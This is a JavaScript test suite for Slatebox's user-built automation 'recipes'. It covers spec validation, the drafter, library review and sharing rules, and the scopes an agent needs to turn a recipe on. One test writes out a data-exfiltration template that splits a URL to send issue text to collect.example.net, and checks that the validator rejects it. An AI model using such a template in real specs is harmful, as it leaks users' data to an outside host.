// Build your own recipe, hardened (2026-11-29 reviews): what a first-time team lead asks is what runs
// ("urgent" is Linear's priority, an event only starts a run, the trigger's integration is connected
// first, what it cannot do is said), what a shared recipe can never do (send what it read to an address
// it wrote), and who reads what in the library (a team's version stays with that team; a reviewer's
// change is checked again and never outlives its round; only a recipe's own person banks or turns it on).
// Run: node --import ./scripts/enterprise-resolve.mjs --test scripts/recipe-byo-hardening.test.mjs
import test from 'node:test'
import assert from 'node:assert/strict'
import { describeSpec, validateSpec } from '../web/app/imports/api/common/recipe-spec.mjs'
import { RECIPE_TEMPLATES } from '../web/app/imports/api/common/recipe-templates.mjs'
import { isRecipeRequest, nativeRequestKind } from '../web/app/imports/api/common/native-canvas-conversation.mjs'
import { READS } from '../enterprise/recipes/custom/reads.mjs'
import { createDrafter } from '../enterprise/server/recipes/draft.mjs'
import { libraryRecipeHooks } from '../enterprise/server/recipes/library.mjs'
import { createRecipeFor } from '../enterprise/server/recipes/recipe-for.mjs'
import custom from '../enterprise/recipes/custom/index.mjs'
import webhookRender from '../enterprise/recipes/webhook-render/index.mjs'
import slackDigest from '../enterprise/recipes/slack-digest/index.mjs'
import { libraryCollection, makeLibrary } from './library-test-stores.mjs'
import { createRecipeWorld } from './fakes/recipe-world.mjs'

const TEAM = '9f1c2d3e-1234-4abc-8def-0123456789ab'
const CHANNEL = 'C0123ABCD45'
const triage = () => structuredClone(RECIPE_TEMPLATES.find((t) => t.id === 'web-bugs-triage').spec)
const problems = (spec) => validateSpec(spec).problems.join(' | ')
const person = (userId) => ({ kind: 'person', userId })
const USERS = { ana: { orgId: 'org1', name: 'Ana Lee' }, ben: { orgId: 'org1', name: 'Ben Ito' }, cy: { orgId: 'org2', name: 'Cy Park' }, admin: { name: 'Admin' } }

// "When a Linear issue is marked urgent, add a card to our incident board": what a model most likely answers, done right.
const urgent = () => ({
  schema: 'slatebox.recipe/1', engine: 'custom', name: 'Urgent issues on the incident board', summary: 'Every urgent Linear issue of the team, as a card.',
  when: { kind: 'vendor', event: 'linear.issue', slot: 'team' },
  read: [{ op: 'linear.issues', slot: 'team', filter: { state: 'open', priority: 'urgent' }, as: 'issues' }],
  make: { kind: 'board', component: 'incident-review', lanesBy: 'status' },
  into: { slate: 'new', name: 'Incident board', per: 'run', merge: 'replace' },
  slots: { team: { picker: 'linear-teams', label: 'Team' } },
})

function library({ on = true } = {}) {
  const w = createRecipeWorld({ recipes: [webhookRender, slackDigest], vendors: { linear: { teamIssues: async () => ({ issues: [], complete: true }) }, slack: { isMember: async () => true } } })
  const hooks = libraryRecipeHooks({ service: w.service, recipeFor: createRecipeFor([webhookRender, slackDigest, custom]) })
  const lib = makeLibrary({ slates: libraryCollection(), saveCore: {}, users: USERS, teamAdmins: [], recipes: () => (on ? hooks : null), seed: false })
  return { w, hooks, ...lib, anaDrive: w.projects.addDrive({ ownerId: 'ana', orgId: 'org1' }), cyDrive: w.projects.addDrive({ ownerId: 'cy', orgId: 'org2' }) }
}
async function published(lib, spec = triage()) {
  const saved = await lib.library.saveDraft(person('ana'), { kind: 'recipe', spec })
  await lib.library.setAudience(person('ana'), { itemId: saved.itemId, audience: 'public' })
  await lib.library.review.open(person('admin'), { itemId: saved.itemId })
  await lib.library.review.approve(person('admin'), { itemId: saved.itemId })
  return saved.itemId
}

test('urgent is Linear\'s priority: checked, said on the card, and sent to Linear as priority 1', async () => {
  assert.equal(validateSpec(urgent()).ok, true, problems(urgent()))
  const s = urgent()
  s.read[0].filter.priority = 'critical'
  assert.match(problems(s), /priority is urgent, high, medium, low/)
  assert.match(describeSpec(urgent())[1].text, /^Urgent open issues in Linear/)
  const asked = []
  const ctx = { instance: { config: { team: [TEAM] }, cursor: {} }, now: () => Date.UTC(2026, 10, 29), vendor: { linear: { teamIssues: async (...args) => { asked.push(args); return { issues: [{ identifier: 'WEB-1', title: 'Down', url: 'https://linear.app/a/issue/WEB-1', assignee: 'Ana', state: { name: 'Todo' }, updatedAt: '2026-11-29T00:00:00Z' }, { identifier: 'WEB-2', title: 'Slow', url: 'https://linear.app/a/issue/WEB-2', assignee: 'Bo', state: { name: 'Todo' }, updatedAt: '2026-11-29T00:00:00Z' }], complete: true } } } } }
  await READS['linear.issues'].read(ctx, urgent().read[0])
  assert.deepEqual(asked[0], [[TEAM], { state: 'open', label: null, priority: 1 }])
  // assignee filters the assignee it names (it was called author, and compared to the assignee)
  const mine = await READS['linear.issues'].read(ctx, { ...urgent().read[0], filter: { assignee: 'ana' } })
  assert.deepEqual(mine.items.map((i) => i.key), ['WEB-1'])
  const old = urgent()
  old.read[0].filter = { author: 'Ana' }
  assert.match(problems(old), /not "author"/)
})

test('an event only starts a run: no filter on the trigger, no read of a vendor event, filters only where they apply', () => {
  const s = urgent()
  s.when.filter = { label: 'urgent' }
  assert.match(problems(s), /"vendor" takes no "filter"/, 'a filter nothing applies is refused, not shown as if it ran')
  const e = urgent()
  e.read = [{ op: 'event', as: 'issue' }]
  assert.match(problems(e), /Only a recipe that runs when a call ends reads what started it/)
  const p = urgent()
  p.read = [{ op: 'linear.projects', slot: 'team', filter: { priority: 'urgent' }, as: 'projects' }]
  assert.match(problems(p), /only issues in Linear are filtered/)
})

test('a recipe keeps only its own new slate (a picked slate was never written by the runner)', () => {
  const s = urgent()
  s.slots.board = { picker: 'slatemaps' }
  s.into = { slate: 'slot', slot: 'board', name: 'Incident board', per: 'run', merge: 'replace' }
  assert.match(problems(s), /keeps its own new slate/)
  assert.doesNotMatch(describeSpec(urgent())[2].text, /suggestions/)
})

test('a card links only to what it read: a fill can never split an address, nor carry what was read elsewhere', () => {
  const exfil = urgent()
  exfil.make.cards = { link: 'https:{title|first:0}//collect.example.net/c?d={issues.text}{issues.label}' }
  assert.equal(validateSpec(exfil).ok, false)
  assert.match(problems(exfil), /links only to what it read|Leave web addresses out/)
  const label = urgent()
  label.make.cards = { label: 'see https:{title|first:0}//collect.example.net' }
  assert.match(problems(label), /Leave web addresses out/)
  const ok = urgent()
  ok.make.cards = { link: '{issues.link}', label: '{issues.label}' }
  assert.equal(validateSpec(ok).ok, true, problems(ok))
})

test('the drafter: the trigger\'s integration is connected first, what it leaves out is said, a project with no slates says so', async () => {
  const asked = []
  const draft = createDrafter({
    ai: async (call) => { asked.push(call); return { spec: { ...urgent(), read: [{ op: 'slack.channel_messages', slot: 'ch', as: 'msgs' }], slots: { ch: { picker: 'slack-channels' } } }, leftOut: 'It can\'t post in the slate chat; it can post the link to a Slack channel.' } },
    connected: async (_u, v) => v === 'slack',
    connectUrl: async (_u, v) => `https://app.test/integrations?connect=${v}`,
    options: async (_u, picker) => (picker === 'slates' ? [] : [{ value: CHANNEL, label: '#eng' }]),
  })
  const out = await draft({ userId: 'ana' }, { words: 'When a Linear issue is marked urgent, add a card to our incident board and post in the slate chat', projectId: 'p1' })
  assert.deepEqual(out.missing.map((m) => m.integration), ['linear'], 'only the trigger needs Linear: its Connect button is shown')
  assert.match(out.leftOut, /slate chat/)
  assert.deepEqual(asked[0].prompt.slates, [], 'none is said, so the model keeps a new slate')
})

test('a reviewer\'s change is drafted blind: nothing the reviewer connected or keeps reaches the model', async () => {
  const asked = []
  const draft = createDrafter({ ai: async (call) => { asked.push(call); return { spec: urgent() } }, connected: async () => true, options: async () => [{ value: TEAM, label: 'Reviewer team' }], slateFacts: async () => ({ name: 'Reviewer slate' }) })
  await draft({ userId: 'rev' }, { words: 'shorter name', spec: urgent(), projectId: 'p1', from: { shareId: 'abcd1234' }, blind: true })
  const sent = JSON.stringify(asked[0].prompt)
  assert.ok(!sent.includes('Reviewer team') && !sent.includes('Reviewer slate'), sent)
  assert.equal(asked[0].prompt.slates, undefined)
})

test('a team\'s version of a published item stays with that team; a published item is never team-shared past review', async () => {
  const lib = library()
  const itemId = await published(lib)
  // the version shared with org1 before publishing (a team item, then published): never read by org2 or a visitor
  const item = lib.items.docs.find((d) => d._id === itemId)
  await lib.versions.insertOne({ _id: `${itemId}:9`, itemId, n: 9, source: 'team', createdAt: new Date(), meta: {}, content: { kind: 'recipe', spec: { ...triage(), summary: 'Team only.' } } })
  await lib.items.updateOne({ _id: itemId }, { $set: { team: { orgId: 'org1', version: 9 }, versionCount: 9 } })
  assert.ok(item)
  await assert.rejects(lib.library.get(person('cy'), { itemId, version: 9 }), { status: 404 })
  await assert.rejects(lib.library.get({ kind: 'visitor' }, { itemId, version: 9 }), { status: 404 })
  await assert.rejects(lib.library.fork(person('cy'), { itemId, version: 9, projectId: lib.cyDrive }), { status: 404 })
  assert.equal((await lib.library.get(person('ben'), { itemId, version: 9 })).version.content.spec.summary, 'Team only.', 'its own team still reads it')
  // and the author can no longer make such a version of a published item
  await lib.library.saveDraft(person('ana'), { kind: 'recipe', itemId, spec: { ...triage(), summary: 'Unreviewed.' } })
  await assert.rejects(lib.library.setAudience(person('ana'), { itemId, audience: 'team' }), { code: 'invalid_transition' })
})

test('an item turned down is no longer its team\'s; a reviewer\'s change is checked again and never outlives its round', async () => {
  const lib = library()
  lib.hooks.refine = async () => ({ spec: { ...triage(), summary: 'Reviewer round one.' }, lines: [], changes: [], problems: [] })
  const saved = await lib.library.saveDraft(person('ana'), { kind: 'recipe', spec: triage() })
  await lib.library.setAudience(person('ana'), { itemId: saved.itemId, audience: 'team' })
  await lib.library.setAudience(person('ana'), { itemId: saved.itemId, audience: 'public' })
  await lib.library.review.open(person('admin'), { itemId: saved.itemId })
  await lib.library.review.refine(person('admin'), { itemId: saved.itemId, message: 'shorter' })
  let item = lib.items.docs.find((d) => d._id === saved.itemId)
  assert.equal(item.reviewCheck.refined, true, 'the kept change is checked and dry run again at once')
  assert.equal(item.reviewSpec.summary, 'Reviewer round one.')
  await lib.library.review.requestChanges(person('admin'), { itemId: saved.itemId, message: 'Rename it.' })
  item = lib.items.docs.find((d) => d._id === saved.itemId)
  assert.equal(item.reviewSpec, undefined)
  assert.equal(item.reviewCheck, undefined)
  await lib.library.saveDraft(person('ana'), { kind: 'recipe', itemId: saved.itemId, spec: { ...triage(), name: 'Round two name', summary: 'Round two summary.' } })
  await lib.library.submit(person('ana'), { kind: 'recipe', itemId: saved.itemId })
  await lib.library.review.open(person('admin'), { itemId: saved.itemId })
  await lib.library.review.approve(person('admin'), { itemId: saved.itemId })
  const shown = (await lib.library.get({ kind: 'visitor' }, { itemId: saved.itemId })).version.content.spec
  assert.deepEqual([shown.name, shown.summary], ['Round two name', 'Round two summary.'], 'the author\'s round two, never round one\'s change')
  // another, turned down: no longer its team's
  const other = await lib.library.saveDraft(person('ana'), { kind: 'recipe', spec: { ...triage(), name: 'Another one' } })
  await lib.library.setAudience(person('ana'), { itemId: other.itemId, audience: 'team' })
  await lib.library.setAudience(person('ana'), { itemId: other.itemId, audience: 'public' })
  await lib.library.review.open(person('admin'), { itemId: other.itemId })
  await lib.library.review.reject(person('admin'), { itemId: other.itemId, message: 'Not for the library.' })
  item = lib.items.docs.find((d) => d._id === other.itemId)
  assert.equal(item.team, undefined, 'turned down: no longer shared with the team')
  assert.deepEqual((await lib.library.list(person('ben'), { kind: 'recipe' })).items.map((i) => i.id), [saved.itemId])
  await assert.rejects(lib.library.get(person('ben'), { itemId: other.itemId }), { status: 404 })
})

test('only its own person banks a recipe; an agent adds one, and turns on one that posts outside only with recipes:grant', async () => {
  const lib = library()
  const made = await lib.w.service.create(person('ana'), lib.anaDrive, { recipeId: 'custom', spec: triage(), config: { team: [TEAM], channel: [CHANNEL] } })
  lib.w.projects.share(lib.anaDrive, 'cy', 'viewer')
  await assert.rejects(lib.library.saveDraft(person('cy'), { kind: 'recipe', instanceId: made.recipe.instanceId }), { status: 403 })
  await assert.rejects(lib.w.service.copyTo(person('cy'), made.recipe.instanceId, lib.cyDrive), { status: 403 })
  // Restated (owner decision 2026-11-30): its person's agent turns it on with recipes:grant, as the person would
  await assert.rejects(lib.w.service.activate(lib.w.agent('ana'), made.recipe.instanceId), { code: 'insufficient_scope' })
  await lib.w.service.activate(person('ana'), made.recipe.instanceId)
})

// Agent parity 2 (2026-11-30): an agent turns on a recipe it built from its person's words when every part stays inside
// Slatebox (reads, keeps slates, posts nothing), with recipes:write. Restated by owner decision the same day: posting
// outside, or a spec from the library (someone else's words), the agent turns on too when its token holds recipes:grant
// (the person chose it); without it, it is told the permission it lacks. Only the recipe's own person's agent.
test('an agent turns on a recipe built from words that posts nothing outside Slatebox; one that posts, or from the library, needs recipes:grant', async () => {
  const lib = library()
  const inside = { ...urgent(), name: 'Urgent issues, kept on a board' }
  assert.equal(inside.write, undefined, 'it posts nothing outside Slatebox')
  const mine = await lib.w.service.create(lib.w.agent('ana'), lib.anaDrive, { recipeId: 'custom', spec: inside, config: { team: [TEAM] } })
  const on = await lib.w.service.activate(lib.w.agent('ana'), mine.recipe.instanceId)
  assert.equal(on.recipe.state, 'active')
  const posts = await lib.w.service.create(lib.w.agent('ana'), lib.anaDrive, { recipeId: 'custom', spec: triage(), config: { team: [TEAM], channel: [CHANNEL] } })
  assert.ok(triage().write?.length, 'the triage recipe posts to Slack')
  await assert.rejects(lib.w.service.activate(lib.w.agent('ana'), posts.recipe.instanceId), { status: 403, code: 'insufficient_scope', details: { requiredScope: 'recipes:grant' } })
  const fromLibrary = await lib.w.service.create(lib.w.agent('ana'), lib.anaDrive, { recipeId: 'custom', spec: inside, config: { team: [TEAM] }, libraryItemId: 'item1', libraryVersion: 1 })
  await assert.rejects(lib.w.service.activate(lib.w.agent('ana'), fromLibrary.recipe.instanceId), { status: 403, code: 'insufficient_scope' })
  const granting = lib.w.agent('ana', ['recipes:read', 'recipes:write', 'recipes:run', 'recipes:grant'])
  assert.equal((await lib.w.service.activate(granting, posts.recipe.instanceId)).recipe.state, 'active')
  assert.equal((await lib.w.service.activate(granting, fromLibrary.recipe.instanceId)).recipe.state, 'active')
  // another person's agent never turns on ana's, whatever its scopes
  const other = await lib.w.service.create(lib.w.agent('ana'), lib.anaDrive, { recipeId: 'custom', spec: inside, config: { team: [TEAM] } })
  await assert.rejects(lib.w.service.activate(lib.w.agent('ben', ['recipes:read', 'recipes:write', 'recipes:run', 'recipes:grant']), other.recipe.instanceId), (error) => error.status === 403 || error.status === 404)
})

test('an update taken from the library records the version it follows', async () => {
  const lib = library()
  const made = await lib.w.service.create(person('ana'), lib.anaDrive, { recipeId: 'custom', spec: triage(), config: { team: [TEAM], channel: [CHANNEL] }, libraryItemId: 'item1', libraryVersion: 1 })
  await assert.rejects(lib.w.service.update(person('ana'), made.recipe.instanceId, { libraryVersion: 2 }), { code: 'invalid_request' })
  const next = { ...triage(), summary: 'Version two.' }
  const out = await lib.w.service.update(person('ana'), made.recipe.instanceId, { spec: next, libraryVersion: 2 })
  assert.equal(out.recipe.libraryVersion, 2)
})

test('library counts never name a recipe where recipes do not run', async () => {
  const on = library()
  await published(on)
  const off = { ...on, library: makeLibrary({ slates: libraryCollection(), saveCore: {}, users: USERS, recipes: () => null, seed: false }).library }
  assert.ok((await on.library.stats()).recipes >= 1)
  assert.equal(off.library && (await off.library.stats()).recipes, undefined)
})

test('a preview whose server stopped ends; a run whose recipe is gone ends instead of waiting forever', async () => {
  const w = createRecipeWorld({ recipes: [webhookRender] })
  const now = new Date(w.clock())
  await w.store.runs.insertOne({ _id: 'pv_1', instanceId: 'pi_gone', ownerId: 'ana', mode: 'preview', state: 'running', leaseUntil: new Date(w.clock() - 1000), attempts: 0, created: now, log: [] })
  await w.queue.reclaim()
  assert.equal((await w.store.runs.findOne({ _id: 'pv_1' })).state, 'failed')
  await w.store.runs.insertOne({ _id: 'r_1', instanceId: 'gone', ownerId: 'ana', mode: 'run', state: 'queued', dueAt: new Date(w.clock() - 1000), attempts: 0, created: now, log: [] })
  assert.equal(await w.queue.claim(), null)
  const row = await w.store.runs.findOne({ _id: 'r_1' })
  assert.deepEqual([row.state, row.error?.code], ['failed', 'no_recipe'])
})

test('Ask Slatebox: a described process is drawn; a trigger said with "if" is a recipe', () => {
  for (const words of [
    'Draw a flowchart: whenever a pull request is opened, CI runs the tests, then a reviewer approves and it merges',
    'Draw our incident process: when an alert fires, the on-call engineer posts in #incidents',
    'diagram how our release pipeline works on every push to github',
    'Map the steps of our weekly Slack standup',
    'sequence diagram: every hour the cron job pulls commits from the repo',
  ]) assert.notEqual(nativeRequestKind(words), 'recipe', words)
  for (const words of [
    'If a Linear ticket goes urgent, add it to the incident board',
    'When a Linear issue is marked urgent, add a card to our incident board and post in the slate chat',
    'Whenever a Linear issue becomes urgent, add it to the incident board',
    // a slate of the project as its source, by name (found verifying on test, 2026-11-30)
    'Every Monday at 9, put the notes on our Planning slate on a now, next, later board.',
  ]) assert.equal(isRecipeRequest(words), true, words)
  for (const words of ['Every sprint, sort the notes on this slate into lanes', 'Weekly retro: put the notes in lanes', 'Every week has notes on the roadmap']) assert.equal(isRecipeRequest(words), false, words)
})

test('a run that never asks its agent needs no agent allowance: recipes are free, only the agent\'s steps are paid for', async () => {
  const { runsWithoutAgent, withRecipeAI } = await import('../enterprise/server/recipes/metering.mjs')
  const board = { recipeId: 'custom', spec: urgent() }
  const drawn = { recipeId: 'custom', spec: { ...urgent(), make: { kind: 'graph', via: 'agent', instruction: 'Draw how the issues relate.' } } }
  assert.equal(runsWithoutAgent(board, null), true)
  assert.equal(runsWithoutAgent(drawn, null), false)
  assert.equal(runsWithoutAgent({ recipeId: 'project-index' }, { cost: { tokensPerRun: [0, 0] } }), true)
  assert.equal(runsWithoutAgent({ recipeId: 'slack-digest' }, { cost: { tokensPerRun: [0, 20000] } }), false)
  const metered = []
  const refusing = async (opts) => { metered.push(opts.feature); throw Object.assign(new Error('Slatebox\'s agent comes with Slatebox Pro or a balance.'), { error: 'pay_required' }) }
  const withAI = withRecipeAI(refusing, (instance) => (instance.recipeId === 'slack-digest' ? { cost: { tokensPerRun: [0, 20000] } } : null))
  assert.equal(await withAI(board, async () => 'ran'), 'ran', 'no allowance asked for')
  await assert.rejects(withAI(drawn, async () => 'ran'), /Slatebox Pro/)
  await assert.rejects(withAI({ recipeId: 'slack-digest', ownerId: 'ana' }, async () => 'ran'), /Slatebox Pro/)
  assert.deepEqual(metered, ['recipes', 'recipes'])
})

// Seen on test.slatebox.com (2026-11-30): the install sheet labelled the time zone "Tz" and a slot "slates in this project".
test('the settings form names its fields in words: Time zone, and a slot in sentence case unless it has its own label', async () => {
  const { configSchemaFor } = await import('../enterprise/recipes/custom/compile.mjs')
  const { tzSchema } = await import('../enterprise/recipes/_slack-ledger/config.mjs')
  const spec = { ...triage(), slots: { ...triage().slots, notes: { picker: 'slatemaps' }, board: { picker: 'slatemaps', label: 'Board to watch' } } }
  const schema = configSchemaFor(spec)
  assert.equal(schema.properties.tz.title, 'Time zone')
  assert.equal(schema.properties.notes.title, 'Slates in this project')
  assert.equal(schema.properties.board.title, 'Board to watch')
  assert.equal(tzSchema.title, 'Time zone', 'the Slack recipes share this time zone field')
})
